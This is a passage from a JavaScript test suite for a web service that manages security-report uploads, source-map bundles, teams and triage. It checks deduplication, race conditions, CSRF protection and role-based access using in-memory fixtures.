    assert.doesNotMatch(encoded, /['()*]/u, 'reserved extended-parameter characters are encoded')
    assert.equal(decodeURIComponent(encoded), filename)
  })
}

for (const [label, filename] of [
  ['short filename', 'export.csv'],
  ['long filename', `${'a'.repeat(250)}.csv`],
  ['encoded path and uppercase suffix', `reports/${'long name '.repeat(30)}.CSV`],
]) {
  test(`managed CSV reports support downloads, filtering, triage, and repository impact: ${label}`, async (t) => {
    const db = openSqliteManagedDb(':memory:')
    t.after(() => db.close())
    const now = Date.now()
    const admin = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
    await db.setUserRole(admin.userId, 'admin')
    const member = await createSession(config, db, { githubUserId: 2, login: 'member', name: null, avatarUrl: null }, now)
    await db.setUserRole(member.userId, 'triage')
    await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.userId }, now)
    const team = randomUUID()
    await db.createTeam(team, 'CSV team', now)
    await db.setTeamRepo(team, 7, null)
    await db.setTeamMember(team, member.userId, { dependencies: false, security: true })
    const { upload, send } = bundleHarness(db)
    const adminCookie = cookiePair(admin.setCookie), memberCookie = cookiePair(member.setCookie)
    const created = await upload('/api/admin/reports', adminCookie, admin.csrfToken, managedCsv, {
      'x-report-filename': encodeURIComponent(filename), 'content-type': 'text/csv', 'x-repo-id': '7',
    })
    assert.equal(created.statusCode, 201)
    const rec = JSON.parse(created.body)
    assert.ok(rec.filename.length <= 200)
    assert.ok(rec.filename.endsWith(filename.endsWith('.CSV') ? '.CSV' : '.csv'), 'truncation must keep the format suffix')
    assert.equal(rec.analyzer, 'codex-security')
    assert.equal(rec.repoEmbedded, false)
    await db.setReportVisible(rec.id, true)
    const view = `/api/reports/${rec.id}`
    const triage = `${view}/triage?team=${team}`
    assert.equal((await send('GET', `/api/admin/reports/${rec.id}`, adminCookie)).body, managedCsv)
    assert.equal((await send('GET', view, adminCookie)).body, managedCsv)
    const own = await send('GET', `/api/teams/${team}/reports`, memberCookie)
    assert.equal(own.statusCode, 200)
    assert.deepEqual(readTeamResponse(JSON.parse(own.body)).reports[0].data.findings.map((finding) => finding.id), managedCsvIds)
    const annotate = (cookie, csrf, id) => upload(triage, cookie, csrf, JSON.stringify({ entries: { [id]: { fix: 'Reviewed' } } }))
    assert.equal((await annotate(memberCookie, member.csrfToken, managedCsvIds[0])).statusCode, 200)
    assert.equal((await annotate(memberCookie, member.csrfToken, managedCsvIds[1])).statusCode, 200, 'external App findings survive dependency restrictions')
    assert.equal((await annotate(adminCookie, admin.csrfToken, managedCsvIds[1])).statusCode, 200)
    assert.deepEqual(Object.keys(JSON.parse((await send('GET', triage, memberCookie)).body).entries).toSorted(), managedCsvIds.toSorted())
    const impact = await send('GET', '/api/admin/repositories/impact?repoId=7', adminCookie)
    assert.equal(impact.statusCode, 200)
    assert.equal(JSON.parse(impact.body).triageCount, 2)
    await db.setTeamMember(team, member.userId, { dependencies: true, security: false })
    assert.deepEqual(JSON.parse((await send('GET', `/api/teams/${team}/reports`, memberCookie)).body).reports[0].data.findings, [])
    assert.deepEqual(JSON.parse((await send('GET', triage, memberCookie)).body).entries, {})
    assert.equal((await annotate(memberCookie, member.csrfToken, managedCsvIds[0])).statusCode, 404)
  })
}


for (const role of ['view', 'triage', 'admin']) {
  test(`report reads return 404 if metadata is deleted while bytes are loading (${role})`, async (t) => {
    const db = openSqliteManagedDb(':memory:')
    t.after(() => db.close())
    const now = Date.now()
    const admin = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
    await db.setUserRole(admin.userId, 'admin')
    const viewer = await createSession(config, db, { githubUserId: 2, login: 'viewer', name: null, avatarUrl: null }, now)
    await db.setUserRole(viewer.userId, role)
    await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.userId }, now)
    const id = randomUUID(), team = randomUUID()
    await db.createTeam(team, 'Restricted CSV team', now)
    await db.setTeamRepo(team, 7, null)
    await db.setTeamMember(team, viewer.userId, { dependencies: false, security: true })
    await db.insertReport({ id, filename: 'export.csv', contentType: 'text/csv', byteSize: managedCsv.length, sha256: 'csv', uploadedBy: admin.userId, repoId: 7, visible: true }, now)
    const store = fakeBlobStore()
    await store.put(id, Buffer.from(managedCsv))
    const { send } = bundleHarness(db, config, store)
    // Authorization succeeds first, but deletion wins before the pending blob
    // read returns. Keep those already-read bytes to reproduce the real race.
    t.mock.method(store, 'get', async (reportId) => {
      const bytes = store.map.get(reportId)
      assert.equal(await db.deleteReport(reportId), true)
      return bytes
    })
    const response = await send('GET', role === 'admin' ? `/api/reports/${id}` : `/api/teams/${team}/reports`, cookiePair(viewer.setCookie))
    assert.equal(response.statusCode, 404)
    assert.deepEqual(JSON.parse(response.body), { error: role === 'admin' ? 'no-report' : 'workspace-changed' })
    assert.ok(!response.body.includes(managedCsvIds[1]), 'never release the forbidden dependency finding')
  })
}

test('report uploads reuse identical content, preserving stored metadata and triage', async t => {
  const f = await managerContentFixture(t)
  const bytes = JSON.stringify({ findings: [{ id: 'imported-finding', file: 'a.js' }] })
  const upload = (body, headers = {}) => f.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, body, headers)
  const first = await upload(bytes, { 'x-report-filename': 'original.json', 'x-repo-id': '7', 'x-repo-directory': 'src' })
  assert.equal(first.statusCode, 201)
  const { id } = JSON.parse(first.body)
  await f.db.setReportVisible(id, true)
  const finding = at(7, 'imported-finding', 'src')
  await f.db.setTriage(finding, { color: 'red' }, f.admin.id, f.admin.login, Date.now())
  const triage = await f.db.listTriage([finding])
  const stored = await f.db.getReport(id)
  const count = f.reportStore.map.size
  for (const headers of [{}, { 'x-report-filename': 'renamed.json', 'x-repo-id': '8', 'x-repo-directory': 'elsewhere' }]) {
    const retry = await upload(bytes, headers)
    assert.equal(retry.statusCode, 200)
    assert.deepEqual(JSON.parse(retry.body), {
      id, slug: stored.slug, filename: 'original.json', sha256: stored.sha256, byteSize: Buffer.byteLength(bytes),
      repoId: 7, repoDirectory: 'src', repoEmbedded: false, analyzer: null, visible: true, bundleId: null, deduped: true,
    })
    assert.deepEqual(await f.db.getReport(id), stored)
    assert.equal(f.reportStore.map.size, count)
    assert.deepEqual(await f.db.listTriage([finding]), triage)
  }
  assert.equal((await upload(bytes.replace('a.js', 'b.js'))).statusCode, 201, 'changed report content gets a new identity')
  assert.equal((await upload(managedCsv, { 'x-report-filename': 'raw.txt' })).statusCode, 400)
  const csv = await upload(managedCsv, { 'x-report-filename': 'scan.csv' })
  assert.equal(csv.statusCode, 201, 'a rejected upload must not prevent a valid CSV retry')
  assert.equal(JSON.parse(csv.body).analyzer, 'codex-security')
  assert.equal((await upload(managedCsv, { 'x-report-filename': 'renamed.csv' })).statusCode, 200)
})

test('concurrent report uploads retain one row and blob, and discard a failed upload', async t => {
  const f = await managerContentFixture(t)
  const originalPut = f.reportStore.put.bind(f.reportStore)
  let release, writes = 0
  const ready = new Promise(resolve => { release = resolve })
  t.mock.method(f.reportStore, 'put', async (id, bytes) => {
    await originalPut(id, bytes)
    if (++writes === 2) release()
    await ready
  })
  const other = bundleHarness(f.db, config, f.reportStore)
  const bytes = JSON.stringify({ findings: [{ id: 'racing-finding' }] })
  const before = f.reportStore.map.size
  const replies = await Promise.all([f, other].map(h => h.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, bytes)))
  assert.deepEqual(replies.map(r => r.statusCode).toSorted(), [200, 201])
  assert.equal(JSON.parse(replies[0].body).id, JSON.parse(replies[1].body).id)
  assert.equal(f.reportStore.map.size, before + 1)
  assert.equal((await f.db.listReports()).filter(r => r.sha256 === JSON.parse(replies[0].body).sha256).length, 1)
  t.mock.method(f.db, 'insertOrReuseReport', () => { throw new Error('database unavailable') })
  const failed = await other.upload('/api/admin/reports', f.adminCookie, f.adminSess.csrfToken, bytes + ' ')
  assert.equal(failed.statusCode, 500)
  assert.equal(f.reportStore.map.size, before + 1, 'failed insertion drops its orphan blob')
})

test('reimporting a workspace reuses reports and bundles, including renamed copies, and keeps shared triage', async t => {
  const { prepareWorkspaceImport, runWorkspaceImport } = await import('../client/managed/workspace-import.js')
  const f = await managerContentFixture(t)
  const bundleBytes = Buffer.from('{"version":3,"sources":["a.js"],"sourcesContent":["code"],"mappings":""}')
  const integrity = bundleIntegrity(bundleBytes)
  const archiveStore = fakeBlobStore(), sourcemapStore = fakeBlobStore()
  const harness = bundleHarness(f.db, config, f.reportStore, createBundleStore(archiveStore, sourcemapStore))
  const content = JSON.stringify({ repo: { github: 'o/r', directory: 'src' }, bundleHashes: [integrity], findings: [{ id: 'workspace-finding', file: 'a.js' }] })
  let loseReportReply = true
  const api = { async send(path, body, headers) {
    const response = body === undefined ? await harness.send('GET', path, f.adminCookie)
      : await harness.upload(path, f.adminCookie, f.adminSess.csrfToken, body instanceof File ? Buffer.from(await body.arrayBuffer()) : JSON.stringify(body), headers)
    assert.ok(response.statusCode < 300, response.body)
    if (path === '/api/admin/reports' && loseReportReply) {
      loseReportReply = false
      throw new Error('lost upload response')
    }
    return JSON.parse(response.body)
  } }
  const teams = []
  let first, firstBundle
  const before = f.reportStore.map.size
  for (let i = 0; i < 2; i++) {
    const plan = await prepareWorkspaceImport({ workspace: { name: `Import ${i}` },
      reports: [{ name: `report-${i}.json`, content }], triage: { 'workspace-finding': { color: 'red' } },
      bundles: [integrity], bundleBlobs: [`source-${i}.map`, `renamed-${i}.map`].map(name => ({ name, integrity, data: bundleBytes.toString('base64') })),
    }, [{ repoId: 7, fullName: 'o/r' }])
    const options = { api, session: { id: f.admin.id, role: 'admin', csrfToken: f.adminSess.csrfToken }, defaultRepo: i === 0 ? 7 : 8, includeTriage: true }
    if (i === 0) await assert.rejects(runWorkspaceImport(plan, options), /lost upload response/u)
    teams.push(await runWorkspaceImport(plan, options))
    first ??= plan.reports[0].uploaded.id
    firstBundle ??= plan.bundles[0].uploaded.id
    assert.equal(plan.reports[0].uploaded.id, first)
    assert.deepEqual(plan.bundles.map(bundle => bundle.uploaded.id), [firstBundle, firstBundle])
    assert.equal(plan.reports[0].uploaded.bundleId, firstBundle)
  }
  assert.equal(f.reportStore.map.size, before + 1)
  assert.equal((await f.db.listBundles()).length, 1)
  assert.equal(sourcemapStore.map.size, 1)
  assert.equal(archiveStore.map.size, 0)
  assert.equal((await f.db.getBundle(firstBundle)).filename, 'renamed-1.map', 'the latest upload names an uploaded bundle')
  const finding = at(7, 'workspace-finding', 'src')
  assert.deepEqual((await f.db.listTriage([finding])).map(row => [row.findingId, row.color]), [[finding, 'red']])
  const catalog = await f.db.listTeamsForUser(f.admin.id)
  for (const team of teams) {
    const imported = catalog.find(row => row.id === team.id)
    assert.equal(imported.reports.filter(r => r.id === first).length, 1)
    assert.deepEqual(imported.bundles.map(b => b.id), [firstBundle])
    assert.deepEqual((await f.db.listTeams()).find(row => row.id === team.id).repos.map(repo => repo.repoId), [7], 'bundle reuse grants its stored repository, not the new default')
  }
})

for (const withBundleBytes of [true, false]) {
  test(`workspace import reuses content from inactive repositories with ${withBundleBytes ? 'uploaded' : 'reference-only'} bundles`, async t => {
    const { prepareWorkspaceImport, runWorkspaceImport } = await import('../client/managed/workspace-import.js')
    const f = await managerContentFixture(t)
    const sourcemaps = fakeBlobStore()
    const harness = bundleHarness(f.db, config, f.reportStore, createBundleStore(fakeBlobStore(), sourcemaps))
    const bundleBytes = Buffer.from('{"version":3,"sources":["a.js"],"sourcesContent":["code"],"mappings":""}')
    const integrity = bundleIntegrity(bundleBytes)
    const content = JSON.stringify({ repo: { directory: 'new/path' }, bundleHashes: [integrity], findings: [{ id: 'reassigned-finding', file: 'a.js' }] })
    const api = { async send(path, body, headers) {
      const response = body === undefined ? await harness.send('GET', path, f.adminCookie)
        : await harness.upload(path, f.adminCookie, f.adminSess.csrfToken, body instanceof File ? Buffer.from(await body.arrayBuffer()) : JSON.stringify(body), headers)
      assert.ok(response.statusCode < 300, response.body)
      return JSON.parse(response.body)
    } }
    const bundle = await api.send('/api/admin/bundles', new File([bundleBytes], 'source.map'),
      { 'x-bundle-filename': 'source.map', 'x-repo-id': '7', 'x-repo-directory': 'old/path' })
    const report = await api.send('/api/admin/reports', new File([content], 'report.json'),
      { 'x-report-filename': 'report.json', 'x-repo-id': '7', 'x-repo-directory': 'old/path' })
    const finding = at(7, 'reassigned-finding', 'old/path')
    await f.db.setTriage(finding, { color: 'red' }, f.admin.id, f.admin.login, Date.now())
    const triage = await f.db.listTriage([finding])
    const before = f.reportStore.map.size
    await f.db.deactivateRepo(7)
    const plan = await prepareWorkspaceImport({ workspace: { name: 'Import inactive content' }, reports: [{ name: 'renamed.json', content }],
      bundles: [integrity], bundleBlobs: withBundleBytes ? [{ name: 'renamed.map', integrity, data: bundleBytes.toString('base64') }] : [],
    }, [{ repoId: 8, fullName: 'o/other' }])
    const team = await runWorkspaceImport(plan, { api, session: { id: f.admin.id, role: 'admin', csrfToken: f.adminSess.csrfToken }, defaultRepo: 8, includeTriage: false })
    assert.equal(plan.reports[0].uploaded.id, report.id)
    const storedBundle = await f.db.getBundle(bundle.id), storedReport = await f.db.getReport(report.id)
    assert.deepEqual([storedReport.repoId, storedReport.repoDirectory, storedReport.visible, storedReport.bundleId], [8, 'new/path', true, bundle.id])
    assert.deepEqual([storedBundle.repoId, storedBundle.repoDirectory], [8, ''])
    assert.equal(f.reportStore.map.size, before)
    assert.equal((await f.db.listBundles()).length, 1)
    assert.equal(sourcemaps.map.size, 1)
    assert.deepEqual(await f.db.listTriage([finding]), triage)
    assert.equal((await f.db.listAllRepos()).find(repo => repo.repoId === 7).active, false, 'import does not reactivate the old repository')
    const imported = (await f.db.listTeamsForUser(f.admin.id)).find(row => row.id === team.id)
    assert.equal(imported.reports.filter(row => row.id === report.id).length, 1)
    assert.deepEqual(imported.bundles.map(row => row.id), [bundle.id])
  })
}

test('concurrent bundle uploads keep only one record and stored blob', async t => {
  const f = await managerContentFixture(t)
  const archives = fakeBlobStore(), sourcemaps = fakeBlobStore()
  const store = createBundleStore(archives, sourcemaps)
  const put = store.put.bind(store)
  let release, writes = 0
  const ready = new Promise(resolve => { release = resolve })
  t.mock.method(store, 'put', async (...args) => {
    await put(...args)
    if (++writes === 2) release()
    await ready
  })
  const replies = await Promise.all([0, 1].map(i => bundleHarness(f.db, config, f.reportStore, store)
    .upload('/api/admin/bundles', f.adminCookie, f.adminSess.csrfToken, '{"sources":[]}', { 'x-bundle-filename': `source-${i}.map` })))
  assert.deepEqual(replies.map(r => r.statusCode).toSorted(), [200, 201])
  assert.equal(JSON.parse(replies[0].body).id, JSON.parse(replies[1].body).id)
  assert.equal((await f.db.listBundles()).length, 1)
  assert.equal(sourcemaps.map.size, 1)
  assert.equal(archives.map.size, 0)
})

test('bundles upload/download/delete: CSRF + role, sha512 dedup, kind, 413/400/404', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const noneSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const { upload, send } = bundleHarness(db, { ...config, maxBundleBytes: 64 })
  const aCk = cookiePair(adminSess.setCookie)
  const B = '/api/admin/bundles'

  // authz / CSRF / validation
  assert.equal((await upload(B, cookiePair(noneSess.setCookie), noneSess.csrfToken, '{}')).statusCode, 403) // 'none'
  assert.equal((await upload(B, aCk, null, '{}')).statusCode, 403) // CSRF missing
  assert.equal((await upload(B, aCk, adminSess.csrfToken, '')).statusCode, 400) // empty
  assert.equal((await upload(B, aCk, adminSess.csrfToken, 'x'.repeat(100))).statusCode, 413) // over the 64-byte cap

  // Upload → 201 with the content-addressed integrity; '.map' → sourcemap kind.
  const body = '{"stasis":1}'
  const up = await upload(B, aCk, adminSess.csrfToken, body, { 'x-bundle-filename': encodeURIComponent('app.js.map') })
  assert.equal(up.statusCode, 201)
  const { id, integrity } = JSON.parse(up.body)
  assert.match(id, /^[0-9a-f-]{36}$/u)
  assert.equal(integrity, bundleIntegrity(Buffer.from(body)))
  const listed = JSON.parse((await send('GET', B, aCk)).body).bundles
  assert.deepEqual([listed.length, listed[0].kind, listed[0].uploadedByLogin], [1, 'sourcemap', 'alice'])

  // Re-upload identical bytes → dedupe to the same row (no second copy).
  const dup = await upload(B, aCk, adminSess.csrfToken, body, { 'x-bundle-filename': encodeURIComponent('copy.map') })
  assert.equal(dup.statusCode, 200)
  assert.deepEqual([JSON.parse(dup.body).id, JSON.parse(dup.body).deduped], [id, true])
  assert.equal(JSON.parse((await send('GET', B, aCk)).body).bundles.length, 1)

  // Download → octet-stream bytes; delete (CSRF) → gone; repeat → 404.
  const dl = await send('GET', `/api/admin/bundles/${id}`, aCk)
  assert.equal(dl.statusCode, 200)
  assert.equal(dl.headers['content-encoding'], 'br')
  assert.equal(brotliDecompressSync(dl.bytes).toString(), body)
  assert.equal(dl.headers['content-type'], 'application/octet-stream')
  assert.equal(dl.headers['x-content-type-options'], 'nosniff')
  assert.equal((await send('DELETE', `/api/admin/bundles/${id}`, aCk, null)).statusCode, 403) // CSRF missing
  assert.equal((await send('DELETE', `/api/admin/bundles/${id}`, aCk, adminSess.csrfToken)).statusCode, 200)
  assert.equal((await send('DELETE', `/api/admin/bundles/${id}`, aCk, adminSess.csrfToken)).statusCode, 404)
  await db.close()
})

test('report↔bundle auto-link (both upload orders) + optional repo link', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  await db.selectRepo({ repoId: 42, fullName: 'o/repo', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const { upload, send } = bundleHarness(db)
  const aCk = cookiePair(adminSess.setCookie)
  const csrf = adminSess.csrfToken

  // ── Order A: bundle first, then a report that references it + links a repo ──
  const bundleA = '{"a":1}'
  const integA = bundleIntegrity(Buffer.from(bundleA))
  const upB = await upload('/api/admin/bundles', aCk, csrf, bundleA, { 'x-bundle-filename': encodeURIComponent('a.map') })
  const bundleAId = JSON.parse(upB.body).id
  const upR = await upload('/api/admin/reports', aCk, csrf, JSON.stringify({ findings: [], bundleHashes: [integA] }), { 'x-repo-id': '42' })
  assert.equal(upR.statusCode, 201)
  assert.deepEqual([JSON.parse(upR.body).bundleId, JSON.parse(upR.body).repoId], [bundleAId, 42])
  let reports = JSON.parse((await send('GET', '/api/admin/reports', aCk)).body).reports
  const rA = reports.find((r) => r.id === JSON.parse(upR.body).id)
  assert.deepEqual([rA.bundleFilename, rA.repoFullName, rA.bundleIntegrity], ['a.map', 'o/repo', integA])

  // ── Order B: report first (bundle absent → unlinked), then the bundle ──
  const bundleB = '{"b":2}'
  const integB = bundleIntegrity(Buffer.from(bundleB))
  const upR2 = await upload('/api/admin/reports', aCk, csrf, JSON.stringify({ findings: [], bundleHashes: [integB] }))
  const r2Id = JSON.parse(upR2.body).id
  assert.equal(JSON.parse(upR2.body).bundleId, null) // not stored yet
  await upload('/api/admin/bundles', aCk, csrf, bundleB, { 'x-bundle-filename': encodeURIComponent('b.map') })
  reports = JSON.parse((await send('GET', '/api/admin/reports', aCk)).body).reports
  const r2 = reports.find((r) => r.id === r2Id)
  assert.equal(r2.bundleFilename, 'b.map') // auto-linked on bundle upload
  assert.equal(r2.bundleIntegrity, integB)

  // Unknown repo id on upload → 400 (validated against the selected set).
  assert.equal((await upload('/api/admin/reports', aCk, csrf, '{"findings":[]}', { 'x-repo-id': '999999' })).statusCode, 400)
  await db.close()
})

test('reports/bundles set-repo: db attach/detach + endpoint (role, CSRF, validation, 404)', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const noneSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const reportId = randomUUID()
  await db.insertReport({ id: reportId, filename: 'r.json', contentType: 'application/json', byteSize: 2, sha256: 'x', uploadedBy: admin.id, repoId: null, bundleId: null, bundleIntegrity: null, visible: true }, now)
  const bundleId = randomUUID()
  await db.insertBundle({ id: bundleId, integrity: 'sha512-Z', filename: 'b.map', kind: 'sourcemap', byteSize: 3, uploadedBy: admin.id, repoId: null }, now)

  // db layer: attach, detach, and not-found.
  assert.equal(await db.setReportRepo(reportId, 7), true)
  assert.equal((await db.listReports())[0].repoId, 7)
  assert.equal(await db.setReportRepo(reportId, null), true)
  assert.equal((await db.listReports())[0].repoId, null)
  assert.equal(await db.setReportRepo(randomUUID(), 7), false) // no such report
  assert.equal(await db.setBundleRepo(bundleId, 7), true)
  assert.equal((await db.listBundles())[0].repoId, 7)

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function post(path, cookie, csrf, payload) {
    const res = mockRes()
    const headers = { 'content-type': 'application/json' }
    if (cookie) headers.cookie = cookie
    if (csrf) headers['x-csrf-token'] = csrf
    const req = new Readable({ read() {} })
    req.method = 'POST'; req.url = path; req.headers = headers
    handler(req, res); req.push(JSON.stringify(payload)); req.push(null)
    await pending
    return res
  }
  const aCk = cookiePair(adminSess.setCookie); const csrf = adminSess.csrfToken
  const RR = '/api/admin/reports/set-repo'
  assert.equal((await post(RR, cookiePair(noneSess.setCookie), noneSess.csrfToken, { reportId, repoId: 7 })).statusCode, 403) // 'none'
  assert.equal((await post(RR, aCk, null, { reportId, repoId: 7 })).statusCode, 403) // CSRF missing
  assert.equal((await post(RR, aCk, csrf, { reportId, repoId: 999 })).statusCode, 400) // repo not selected
  assert.equal((await post(RR, aCk, csrf, { reportId: 'nope', repoId: 7 })).statusCode, 404) // no such report
  assert.equal((await post(RR, aCk, csrf, { reportId, repoId: 7 })).statusCode, 200) // attach
  assert.equal((await db.listReports())[0].repoId, 7)
  assert.equal((await post(RR, aCk, csrf, { reportId, repoId: null })).statusCode, 200) // detach
  assert.equal((await db.listReports())[0].repoId, null)
  // bundle endpoint: the set-repo exact path is matched before the per-id prefix.
  assert.equal((await post('/api/admin/bundles/set-repo', aCk, csrf, { bundleId, repoId: 7 })).statusCode, 200)
  await db.close()
})

test('db: teams — create/list/delete, repo (+path) & member (+perms) links, FK cascade', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: uid }, now)
  const tId = randomUUID()
  assert.equal(await db.createTeam(tId, 'Blue', now), true)
  assert.equal(await db.createTeam(randomUUID(), 'Blue', now), false) // name taken (UNIQUE)
  assert.deepEqual(await db.getTeam(tId), { id: tId, slug: tId.split('-').at(-1), name: 'Blue', hidden: false })
  assert.deepEqual(await db.listUserOptions(), [{ id: uid, login: 'alice', name: null, role: 'none' }])

  await db.setTeamRepo(tId, 7, 'src/app')
  await db.setTeamMember(tId, uid, { dependencies: true, security: false })
  let [t] = await db.listTeams()
  assert.deepEqual(t.repos, [{ repoId: 7, fullName: 'o/r', path: 'src/app' }])
  assert.deepEqual(t.members, [{ userId: uid, login: 'alice', dependencies: true, security: false }])

  // Upsert: refresh the path (→ null) + flip perms.
  await db.setTeamRepo(tId, 7, null)
  await db.setTeamMember(tId, uid, { dependencies: true, security: true })
  ;[t] = await db.listTeams()
  assert.equal(t.repos[0].path, null)
  assert.deepEqual([t.members[0].dependencies, t.members[0].security], [true, true])

  // Deselecting the repo cascades the managed_team_repo link away.
  await db.deselectRepo(7)
  ;[t] = await db.listTeams()
  assert.deepEqual(t.repos, [])

  assert.equal(await db.removeTeamMember(tId, uid), true)
  assert.equal(await db.removeTeamMember(tId, uid), false) // already gone
  assert.equal(await db.deleteTeam(tId), true)
  assert.deepEqual(await db.listTeams(), [])
  await db.close()
})

test('db: renameTeam — ok, same-name idempotent, name-taken, not-found', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const a = randomUUID(); const b = randomUUID()
  await db.createTeam(a, 'Alpha', now)
  await db.createTeam(b, 'Beta', now)
  assert.equal(await db.renameTeam(a, 'Alpha 2', now), 'ok')
  assert.equal((await db.getTeam(a)).name, 'Alpha 2')
  assert.equal(await db.renameTeam(a, 'Alpha 2', now), 'ok') // same name is idempotent
  assert.equal(await db.renameTeam(a, 'Beta', now), 'name-taken') // taken by b
  assert.equal((await db.getTeam(a)).name, 'Alpha 2') // unchanged after the clash
  assert.equal(await db.renameTeam(randomUUID(), 'Gamma', now), 'not-found')
  await db.close()
})

test('GET /api/teams + db.listTeamsForUser: a user sees only their own teams', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const aliceSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const bobSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const alice = (await readSession(config, db, cookiePair(aliceSess.setCookie), now)).user
  const bob = (await readSession(config, db, cookiePair(bobSess.setCookie), now)).user
  const blue = randomUUID(); const red = randomUUID()
  await db.createTeam(blue, 'Blue', now)
  await db.createTeam(red, 'Red', now)
  await db.setTeamMember(blue, alice.id, { dependencies: false, security: false })
  await db.setTeamMember(red, alice.id, { dependencies: false, security: false })
  await db.setTeamMember(blue, bob.id, { dependencies: false, security: false })

  // db: alice in Blue+Red (name-sorted), bob in Blue only.
  assert.deepEqual((await db.listTeamsForUser(alice.id)).map((t) => t.name), ['Blue', 'Red'])
  assert.deepEqual((await db.listTeamsForUser(bob.id)).map((t) => t.name), ['Blue'])

  // Each team names its own repositories, by name, nothing attached to them
  // needed; a path grant is listed by its path.
  for (const [repoId, fullName] of [[7, 'o/zeta'], [8, 'o/alpha']]) {
    await db.selectRepo({ repoId, fullName, private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: alice.id }, now)
  }
  await db.setTeamRepo(blue, 7, null)
  await db.setTeamRepo(blue, 8, 'packages/b')
  await db.setTeamRepo(blue, 8, 'packages/a')
  await db.setTeamRepo(red, 8, null)
  assert.deepEqual((await db.listTeamsForUser(alice.id)).map((t) => [t.name, t.repos]), [
    ['Blue', [{ repoId: 8, fullName: 'o/alpha', path: 'packages/a' }, { repoId: 8, fullName: 'o/alpha', path: 'packages/b' }, { repoId: 7, fullName: 'o/zeta', path: null }]],
    ['Red', [{ repoId: 8, fullName: 'o/alpha', path: null }]],
  ])
  assert.deepEqual((await db.listTeamsForUser(bob.id)).map((t) => t.repos.map(repo => repo.fullName)), [['o/alpha', 'o/alpha', 'o/zeta']])

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function get(cookie) {
    const res = mockRes()
    handler({ method: 'GET', url: '/api/teams', headers: cookie ? { cookie } : {} }, res)
    await pending
    return res
  }
  assert.equal((await get(null)).statusCode, 401) // unauthenticated
  // A signed-in 'none' account cannot read even its own team membership.
  assert.equal((await get(cookiePair(bobSess.setCookie))).statusCode, 403)
  await db.setUserRole(bobSess.userId, 'view')
  assert.deepEqual(JSON.parse((await get(cookiePair(bobSess.setCookie))).body).teams.map((t) => t.name), ['Blue'])
  await db.close()
})

const PLAIN_REPORT = '{"findings":[{"id":"plain","file":"src/a.js"}]}'
test('team reports: read iff admin, OR (>=view role AND in a team holding the repo)', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  // alice is explicitly approved as admin and deliberately NOT in any team.
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const viewerSess = await createSession(config, db, { githubUserId: 2, login: 'viewer', name: null, avatarUrl: null }, now + 1000)
  const nonerSess = await createSession(config, db, { githubUserId: 3, login: 'noner', name: null, avatarUrl: null }, now + 2000)
  const outsiderSess = await createSession(config, db, { githubUserId: 4, login: 'outsider', name: null, avatarUrl: null }, now + 3000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  const viewer = (await readSession(config, db, cookiePair(viewerSess.setCookie), now)).user
  const noner = (await readSession(config, db, cookiePair(nonerSess.setCookie), now)).user
